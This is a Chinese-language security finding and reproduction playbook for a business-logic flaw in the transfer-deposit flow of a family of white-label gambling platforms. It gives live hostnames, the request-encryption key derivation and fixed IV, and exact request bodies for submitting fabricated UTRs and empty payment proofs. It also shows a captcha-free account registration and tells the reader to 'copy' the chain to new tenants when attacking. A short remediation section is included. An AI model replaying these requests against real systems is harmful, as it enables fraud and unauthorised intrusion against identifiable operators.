# WG-lobby 系白标资金盘 · 转账存款（Transfer / payKind=200）凭证零服务端校验

## 0. 目标与环境
- 入口链：`POST /hall/api/finance/pay/offlineOrderV3` → [`POST /hall/api/finance/certify/uploadpay`（可选）] → `POST /hall/api/finance/pay/transferConfirm`（或 V2 口 `transferConfirmV2`）
- 已实测租户（同一套后端，逐字段同构）：
  | siteCode | currency | 入口 host | 说明 |
  |---|---|---|---|
  | 101 | USDT | — | finding 369（2026-11-08） |
  | 1579 | USDT | 主网关 `7g61g-*` | finding 388（2026-11-09） |
  | 1579 | USDT | 第二 api_domain `g65reg-*` | finding 893（2026-11-10），与主网关同一后端 |
  | 1751 | CNY | — | finding 388（2026-11-09） |
  | 1863 | CNY | `d23b589l4be0kc.cloudfront.net` | finding 1051（2026-11-12），CloudFront 前端直连 |
  | **1167** | **USDT（USDT-ERC-20）** | **`d28sv6t2zi4o72.cloudfront.net`** | **finding 1095（2026-11-12），V1+V2 双口实测** |
- 身份：自注册普通会员 `account_type=2`；**无需真实入金、无需提现密码、无需管理员权限，余额 0 即可**
- 结果：订单 `status` 由 `1 / 等待支付` 位移到 `8 / 确认中（Under confirmation）`；会员余额未增加、`payedtime` 恒 0

## 1. 请求信封（同族通用）
```
头：
  siteCode: <租户号>
  currency: <该租户启用币种，如 USDT / CNY>
  x-version: 9
  token: <session_key>
  x-object-id: {"uid":"<uid>"}
  device: <任意同族设备标识>
  x-data-mode: chipher          # 仅密文路由需要

密文体：
  key = md5(session_key + uid)[:16]   # 16 字节 ASCII
  iv  = 5421698523412578              # 固定
  AES-128-CBC -> ZeroPadding -> Base64 作为 body
```
- **例外路由**：`payplatformlistV3` 的 `crypto:enable=false`，**必须发明文 JSON**；送密文回 `41050 Packet analysis error`。
- `uploadpay` 是 multipart，**去掉** `x-data-mode` 与 JSON `Content-Type`。
- 同族不同租户 1579(USDT)/1751(CNY)/1863(CNY)/1167(USDT) 结构一模一样，只换 host/siteCode/currency。
- 前端可挂在 CloudFront 上（如 1863 的 `d23b589l4be0kc.cloudfront.net`、1167 的 `d28sv6t2zi4o72.cloudfront.net`）：网关路径仍是 `/hall/api/*`，指纹（SPA、信封、staticToken、k1 派生方式）完全一致。

## 2. 复现步骤（每步都带判据）

### 2.1 读真实转账通道（明文）—— 最容易取错键的一步
```
POST /hall/api/finance/pay/payplatformlistV3
siteCode: <租户号>
currency: <USDT|CNY>
token: <session_key>

{"payplatformid": <数字通道ID>, "payCurrency": "<USDT|CNY>", "payKind": 200}
```
返回 200 `{"code":1,...}`，形如：
```
{"code":1,
 "paymentid": 2004,                          ← 顶层 paymentid：建单就用它
 "list":[{"id": 90044,                        ← receive_id：用 list[0].id
           "paymentid": 22,                   ← 陷阱！这是子通道自身编号，不是建单用的
           "bank_name":"USDT-TRC-20",
           "bank_no":"<PLATFORM_ADDRESS>",
           "charge_rate":3.8,"min":5}]}
```
实测取值（1579/1751/1863/1167 同值）：**顶层 `paymentid=2004`，`receive_id=90044`**。
1863（CNY）建单后回显 `payment_id=9 / payment_name=银行卡`，而通道 id 仍是平台级 2004/90044 —— 通道编号是平台级共享的。
1167 的通道回显为 `bank_name=USDT-ERC-20 / bank_no=<PLATFORM_ADDRESS>`，仍是 2004/90044。

> ⚠ 把 `list[0].paymentid`（如 22）当顶层 `paymentid` 用 → `41050 "Payment method error"`。
> 曾经「9727 户建单失败」就是取错这个键，别误判成"通道不可用"。

### 2.2 建充值单（密文）
```
POST /hall/api/finance/pay/offlineOrderV3
<全套会话头> + x-data-mode: chipher

明文：
{"paymentid":2004,"receive_id":90044,"money":"5","payCurrency":"USDT",
 "mergeStatus":0,"pnt":"NORMAL","memberReduceMode":0,"activeConfig":{},"name":""}
```
判据：
```
{"code":1,"data":{"order_no":"<ORDER_NO>","status":1,"status_name":"等待支付",
 "amount":"5.06","payedtime":0,...}}
```
实测：1579 主网关 `order_no=200157925040000189502` amount 5.02 / gift 0.19；
1751（money=100, CNY）`order_no=200175125040000029436` amount 100.07 / gift 2；
1579 第二网关 `order_no=200157925050003210650` amount 5.06（与主网关单号连号，同后端证据）；
**1863（money=100, CNY）`order_no=200186325080000180283` amount 100 / payment_id=9「银行卡」/ status=1**；
**1167（money=5, USDT）`order_no=200116725070000045802` status=1 / status_name=等待支付 / payedtime=0**。

> 最小体 `{paymentid,receive_id,money,payCurrency}` 同样 `code=1`（非严格白名单）。
> 建单不要求余额：会员 gold=0 时依然 `code=1`。
> **CNY 户有最低档**：1863 上 money=2/5/10/50 → `41050「输入金额不在有效范围」`，money=100 才 `code=1`。先试 100 起，别把最低额限制误判成通道不可用。USDT 户 5 起即可（1167 用 money=5 成功）。

### 2.3 读凭证开关（可选，用于定性）
```
POST /hall/api/finance/pay/orderInfo   （密文 {"order_no":"<ORDER_NO>"}）
```
回读可见 `transferCertificateSwitch:2`、`utrSwitch:0`、`realNameSwitch:0`、`remarkSwitch:0`、`giftAmount`。
即：服务端根本没开必填校验。

### 2.4 （可选）上传任意自建截图
```
POST /hall/api/finance/certify/uploadpay
<会话头，无 x-data-mode，无 JSON Content-Type>
Content-Type: multipart/form-data
字段：uploadfile=<自建图片，实测 68B PNG>
```
判据：`{"code":1,"data":{"successLinks":["https://<TENANT_BUCKET>.oss-accelerate.aliyuncs.com/pay/<FILE>.png"],"fileSize":68}}`
→ 任意文件落租户 OSS 桶并回公网可读 URL（无类型/内容/大小限制）。

> 2026-11-10 / 2026-11-12 实测：**此步可完全跳过**，`transferCertificate` 直接传空串，confirm 照样成功（1579 第二网关、1863、1167 均如此）。

### 2.5 提交完全虚构的凭证（V1 蛇形键）
```
POST /hall/api/finance/pay/transferConfirm
<会话头> + x-data-mode: chipher

明文：
{"order_no":"<ORDER_NO>","name":"","utrCode":"<虚构交易号/UTR>",
 "payRemark":"selftest","userRemark":"selftest",
 "transferCertificate":"<步骤2.4 的 URL，或空串>"}
```
服务端响应：`{"code":1,"msg":"返回成功","data":{}}`（88B / 1863 上 108B / 1167 上同）
→ 不校验 UTR/交易号真伪、不校验截图内容（甚至不要求截图）、不校验实名（name 空）、不校验金额是否匹配。
1863 实测用 `utrCode="FAKEUTR35909xxxxx"` + `transferCertificate=""` + `name=""` 一次通过；
1167 实测 `utrCode="TESTUTR1794514324"` + `transferCertificate=""` + `name=""` 一次通过。

### 2.5b 提交凭证（V2 口，驼峰键，另一条等价路由）
```
POST /hall/api/finance/pay/transferConfirmV2
<会话头> + x-data-mode: chipher

明文：
{"orderNo":"<ORDER_NO>","utr":"<虚构UTR>","transferCertificate":"","name":""}
```
判据：`{"code":1,"data":{}}`（无 msg 字段），随后 `orderInfo` 同样 `status=8`。
1167 实测：`{"orderNo":"200116725070000060440","utr":"TESTUTR2","transferCertificate":"","name":""}` → 200 `{"code":1,"data":{}}`。
- **键名严格**：V2 口只认驼峰 `orderNo`/`utr`；用蛇形 `order_no` → `41050「订单不存在」`（1167 实测）。
- 每单只能用一次（已推进 8 的单再提交不再变化）。
- V2 与 V1 是两条独立路由，打 V1 不通时换 V2 试。

### 2.6 读回订单状态 + 余额（判据闭环）
```
POST /hall/api/finance/pay/orderInfo  （密文 {"order_no":"<ORDER_NO>"}）
```
→ `status:1 → 8`、`status_name:"确认中"`、`notifyTime` 已写入、**`payedtime:0`**。
数分钟后复读仍为 `status=8`、`payedtime=0`（状态已落库，不是瞬时回显）。1863 上 `notifyTime=1794504367`，1167 上 `notifyTime=1794514324`。

```
POST /hall/api/gameCenter/gold   （密文 {}）
```
→ `{"code":1,"data":{"game_gold":0,"bonus":"0","totalGold":"0"}}` → 余额零位移。
1863 上 `claim`/`userInfo` 的 `totalDeposit` 仍为 0。

## 3. 跨租户同构证据（关键结论）
| 租户 | 币种 | 入口 | order_no | amount / gift | 顶 paymentid / receive_id | confirm 口 | 回读 | gold |
|---|---|---|---|---|---|---|---|---|
| 101 | USDT | — | （finding 369） | 5 / — | 2004 / 1620114 | transferConfirm | 1→8, payedtime=0 | 0/0/0 |
| 1579 | USDT | 主网关 | 200157925040000189502 | 5.02 / 0.19 | 2004 / 90044 | transferConfirm | 1→8, payedtime=0 | 0/0/0 |
| 1579 | USDT | 第二 api_domain | 200157925050003210650 | 5.06 / — | 2004 / 90044 | transferConfirm（空截图/空实名） | 1→8, payedtime=0 | 0/0/0 |
| 1751 | CNY | — | 200175125040000029436 | 100.07 / 2 | 2004 / 90044 | transferConfirm | 1→8, payedtime=0 | 0/0/0 |
| 1863 | CNY | CloudFront | 200186325080000180283 | 100 / — | 2004 / 90044 | transferConfirm（虚构 UTR + 空截图 + 空实名） | 1→8, payedtime=0 | 0/0/0 |
| 1167 | USDT(ERC-20) | CloudFront | 200116725070000045802 / …060440 | 5 / — | 2004 / 90044 | transferConfirm + **transferConfirmV2** | 1→8, payedtime=0 | 0/0/0 |

六组同代码、同接口、同参数形态、同结果 → **平台级实现缺陷**，不是某个租户配错了开关。
新开一户时，先按 2.1 确认该户 `paymentid/receive_id`（可能不同）、并按 2.2 探最低金额档，其余流程可照抄。
**另一个常见误判**：某租户被判「无在线支付通道」后就不再试。1167 此前正是被这样判定，实际纯转账存款通道（payKind=200）上完全成立 —— 只要 `payplatformlistV3` 能吐出 `paymentid/receive_id`，转账存款链就存在。

## 4. 判定口径
- **成立条件**：`transferConfirm`（或 V2）返回 `code=1`，且 `orderInfo` 的 `status` 由 1 变为 8「确认中」、`payedtime=0`。
- **不成立/别误判**：只拿到 `code=1` 不算完成，必须回读订单状态；`payedtime:0` 是"钱没到"的铁证；`status=8` 且余额为 0 说明入账未发生。
- **影响边界**：服务端只记录凭证、推进状态，**不产生余额**；唯一剩余控制点是后台管理员人工审核。会员侧 `/api/finance/pay/*` 共 21 条路由中**不存在** confirm/audit/pass/approve 的收款单审批端点。因此该缺陷单独利用不能直接入账，与写侧鉴权断层（同批 /hall/api 审计结论）组合时才具备实际风险。

## 5. 常见失败原因
| 现象 | 原因 |
|---|---|
| `41050 Packet analysis error` | 对 `payplatformlistV3` 送了密文；该路由 `crypto:enable=false`，必须明文 |
| `41050 Parameter exception` | 用 `offlineOrderV4` 套 `offlineOrderV3` 的体；键名/版本契约不同 |
| `41050 Payment method error` | **取键错误**：把 `list[].paymentid`(如 22) 当顶层 `paymentid`；顶层应是响应的 `paymentid`(如 2004)，`receive_id` 才用 `list[0].id`(如 90044) |
| 建单失败 | `paymentid` / `receive_id` 是自造的；必须取自 `payplatformlistV3` 真实返回值；`payCurrency` 必须与该户 `currency` 一致 |
| `41050 输入金额不在有效范围` | 低于该户最低档：CNY 户（1751/1863）最低 100，2/5/10/50 均被拒；USDT 户最低 5 |
| `uploadpay` 报错 | 带了 `x-data-mode` 或 JSON Content-Type；该接口是 multipart，字段名 `uploadfile` |
| V2 口回 `41050 订单不存在` | V2 只认驼峰 `orderNo`/`utr`；传了蛇形 `order_no`，或该单不属于当前 uid / 已被处理 |
| `code=1` 但 status 没变 8 | 提交的 `order_no` 不属于当前 uid，或该单已被处理；用本会话建的单重试 |
| `{"errorCode":41050,"code":0,"msg":"订单不存在"}` | 匿名/跨账号提交他人订单号；confirm 按「会话 uid + order_no」联合查单，属正常鉴权，不是绕过点。`refreshStatus` / `transferCancelV2` 走会员侧也回这个 |
| `{"err_code":410099,"msg":"The current device has been logged out"}` | token 为随机/已失效；需先取得真实会员会话 |
| 到处返回 200 但内容不是后端 JSON | 走了系统代理拿到代理页（假 200）；`requests(trust_env=False)` / `curl --noproxy '*'` |

## 6. 前端静态依据（契约来源）
- 会员交互 chunk 的 transfer 分支显式构造：
  `{paymentid, receive_id, money, payCurrency, mergeStatus, pnt, name, payAddress, memberReduceMode, activeConfig}`
- 充值弹窗 chunk 的提交仅取 6 键：
  `{order_no, name, utrCode, payRemark, userRemark, transferCertificate}`
- V2 口对应前端另一版契约：`{orderNo, utr, transferCertificate, name, status, payedTime}`（驼峰）。
- 说明前端本身没有对 UTR/截图做任何校验，且上传与确认是两个独立请求，服务端也未把它们关联到真实资金流。

## 7. 修复建议（给防守方）
- `transferConfirm` / `transferConfirmV2` 必须服务端核验：UTR/交易号在链上真实存在、金额/收款地址匹配、截图 OCR/元数据校验、实名与账户主体一致。
- 订单状态 8 只能由「链上到账确认任务」写入，不能由会员请求直接置位；会员侧接口禁止写 `status`。
- `uploadpay` 做类型/大小/内容校验，OSS 桶设置私有读 + 签名 URL。
- 下线冗余旧路由（V1/V2 并存即多一个未加固入口）。

## 8. 同租户第二 api_domain 网关：与主网关同一后端（2026-11-10 实测 / finding 893）
- 目标：`https://g65reg-g8s6gs-41hth2d.sdwuabgtryujetgyrhdjs.com`（siteCode=1579 / USDT 的第二个 api_domain）
- 与主网关 `https://7g61g-h8sg1-6sg9s2.sdwuydnykgbertfgyhdjs.com` 的关系（三条独立证据）：
  1. 两边 `staticToken` 相同（同一平台级公开 token）；
  2. 同一平台 `sign_key`；
  3. 同一账号会话（`uid=<MEMBER_UID>`，account_type=2）在两边都有效，且建单 **order_no 连号**（主网关 200157925040000189502 / 第二网关 200157925050003210650）。
  → 同一业务后端的多入口。**进攻时哪个域名可达就用哪个，指纹（SPA、信封、staticToken、k1 派生方式）一致即照抄参数。**
- 最短链（跳过 uploadpay）：
  ```
  1) POST /hall/api/finance/pay/payplatformlistV3  (明文)
     {"payplatformid":210083,"payCurrency":"USDT","payKind":200}
     → 200/8280B {"code":1,"data":{"paymentid":2004,"list":[{"id":90044,"bank_no":"<PLATFORM_ADDRESS>"}]}}
  2) POST /hall/api/finance/pay/offlineOrderV3     (密文)
     {"paymentid":2004,"receive_id":90044,"money":"5","payCurrency":"USDT",
      "mergeStatus":0,"pnt":"NORMAL","memberReduceMode":0,"activeConfig":{}}
     → 200/2284B {"code":1,"data":{"order_no":"200157925050003210650","status":1,
        "status_name":"等待支付","amount":"5.06","payedtime":0}}
  3) POST /hall/api/finance/pay/transferConfirm     (密文)
     {"order_no":"200157925050003210650","name":"","utrCode":"TESTUTR<rand>",
      "payRemark":"selftest","userRemark":"selftest","transferCertificate":""}
     → 200/88B  {"code":1,"msg":"返回成功","data":{}}
  4) POST /hall/api/finance/pay/orderInfo           (密文)
     {"order_no":"200157925050003210650"}
     → status=8,"status_name":"确认中",notifyTime=1794309977,payedtime=0,
       transferCertificate="",utrSwitch=0,realNameSwitch=0
  5) POST /hall/api/gameCenter/gold                 (密文 {})
     → {"code":1,"data":{"game_gold":0,"bonus":"0","totalGold":"0"}}
  ```
- 新结论：**`transferCertificate` 传空串（完全不上传截图）也能把订单推进到 8** —— 上传接口不是必须前置，凭证内容校验为零比原结论更彻底。

## 9. 阴性对照：confirm 的鉴权边界（避免误报成未授权/越权）
- `transferConfirm` 的服务端查单是「**会话 uid + order_no**」联合查询，实测：
  - 匿名 guest（仅 staticToken，无会员会话）对**本人单**、对**同域其他会员单**、对**历史单 200157925040000189502** 提交 → 均 `200/71B {"errorCode":41050,"code":0,"msg":"订单不存在"}`；
  - 随机 UUID 作 token → `{"err_code":410099,"msg":"The current device has been logged out"}`。
- 结论：**不存在「匿名/跨账号替他人订单提凭证」的面**，登录校验与订单归属校验都在；缺陷严格限定在「**自有订单**的凭证内容零校验 + 状态可被会员请求置位」。
- 报告口径：写「业务逻辑/凭证校验缺失」，不要写「未授权」或「越权」。提交无效 `order_no` 或他人 `order_no` 回 41050「订单不存在」，也正好可作为自检判据。

## 10. 租户 1863（CNY，CloudFront 前端）全链实测（2026-11-12 / finding 1051）
- 入口：`POST https://d23b589l4be0kc.cloudfront.net/hall/api/finance/pay/transferConfirm`
- 前置：`POST /hall/api/member/register%0a` 免验证码现铸普通会员（实测 uid=371987471，account_type=2，gold=0，未绑卡、无 KYC、totalDeposit=0）。
- 信封：头 `siteCode:1863`、`currency:CNY`、`token:<session_key>`、`x-object-id:{"uid":"<uid>"}`、`x-data-mode:chipher`、`x-version:9`；
  body = AES-128-CBC(key=`md5(session_key+uid)[:16]`, IV=`5421698523412578`, ZeroPadding, Base64)。
- 建单：`offlineOrderV3 {"paymentid":2004,"receive_id":90044,"money":"100","payCurrency":"CNY","mergeStatus":0,"pnt":"NORMAL","memberReduceMode":0,"activeConfig":{},"name":""}`
  → `200/2220B {"code":1,"data":{"order_no":"200186325080000180283","payment_id":9,"payment_name":"银行卡","amount":"100","status":1,"status_name":"等待支付","payedtime":0}}`
  金额 2/5/10/50 → `41050「输入金额不在有效范围」`（CNY 户最低 100）。
- 提凭证：`transferConfirm {"order_no":"200186325080000180283","name":"","utrCode":"FAKEUTR35909xxxxx","payRemark":"selftest","userRemark":"selftest","transferCertificate":""}`
  → `200/108B {"code":1,"msg":"返回成功","data":{}}`（UTR 完全虚构、截图空、实名空）。
- 回读：`orderInfo {"order_no":"200186325080000180283"}` → `status:8`、`status_name:"确认中"`、`notifyTime:1794504367`、`payedtime:0`。
- 余额：`gameCenter/gold {}` → `{"code":1,"data":{"game_gold":0,"totalGold":"0"}}`；`userInfo` 的 `totalDeposit=0`。
- 同会话对照：`transferCancel {"order_no":"<本人另一单>"}` → `code=1` 且 `status:9「存款取消」`；`refreshStatus {"order_no":"<本人单>"}` → `41050「订单不存在」`。
- 结论：1863 与 101/1579/1751 同型；会员侧可单方面把自有充值单置为「确认中」，唯一剩余控制点是后台人工审核。

## 11. 租户 1167（USDT / USDT-ERC-20，CloudFront 前端）全链实测（2026-11-12 / finding 1095）
**这一户此前被判「无在线支付通道」，实际纯转账存款（payKind=200）链完全成立 —— 判「无通道」时一定要再试这条。**
- 入口：`POST https://d28sv6t2zi4o72.cloudfront.net/hall/api/finance/pay/offlineOrderV3` → `transferConfirm` / `transferConfirmV2` → `orderInfo`
- 前置：普通会员会话（实测 uid=361584028，account_type=2，**余额 0、无实名/KYC**；本平台 `validatePassed=1` 即可匿名取得）。
  头：`siteCode:1167` / `currency:USDT` / `x-version:9` / `x-data-mode:chipher` / `token:<session_key>` / `x-object-id:{"uid":"361584028"}`；
  信封：`key=md5(session_key+uid)[:16]` ASCII、`IV=5421698523412578`、AES-128-CBC + ZeroPadding + Base64。
- 必须 `--noproxy` 直连 / `requests(trust_env=False)`，否则代理页造出假 200。
- ① 建单（offlineOrderV3，密文）：
  ```json
  {"paymentid":2004,"receive_id":90044,"money":"5","payCurrency":"USDT",
   "mergeStatus":0,"pnt":"NORMAL","name":"","payAddress":"","memberReduceMode":0,"activeConfig":{}}
  ```
  → `200 {"code":1,"data":{"order_no":"200116725070000045802","status":1,"status_name":"等待支付","bank_name":"USDT-ERC-20","bank_no":"<PLATFORM_ADDRESS>","payedtime":0}}`
- ② 提凭证 V1（蛇形键，密文）：
  ```json
  {"order_no":"200116725070000045802","name":"","utrCode":"TESTUTR1794514324",
   "payRemark":"selftest","userRemark":"selftest","transferCertificate":""}
  ```
  → `200 {"code":1,"msg":"返回成功","data":{}}`（UTR 虚构、截图空、实名空）
- ③ 回读：`orderInfo {"order_no":"200116725070000045802"}` → `status:8`、`status_name:"确认中"`、`notifyTime:1794514324`、`payedtime:0`
- ④ V2 口（**驼峰键**，独立路由，同样零校验）：
  `offlineOrderV3` 另建一单 → `order_no=200116725070000060440`；
  `transferConfirmV2 {"orderNo":"200116725070000060440","utr":"TESTUTR2","transferCertificate":"","name":""}` → `200 {"code":1,"data":{}}`；
  `orderInfo` → `status:8 确认中`。每单只能用一次。
- ⑤ 余额：`gameCenter/gold {}` → `{"code":1,"data":{"game_gold":0,"bonus":"0","totalGold":"0"}}`
- 阴性对照（1167 实测）：`transferConfirmV2` 传蛇形 `order_no` → `41050 订单不存在`；`refreshStatus` / `transferCancelV2` → `41050`；`offlineOrderV4`（V3 体或 alt 体）→ `41050 参数异常`。
- 结论：1167 是第五个受影响租户（101/1579/1751/1863/1167），且证明 **V2 口是同一缺陷的等价入口**；缺陷不产生余额，入账仍需后台人工审核，影响边界与前述一致。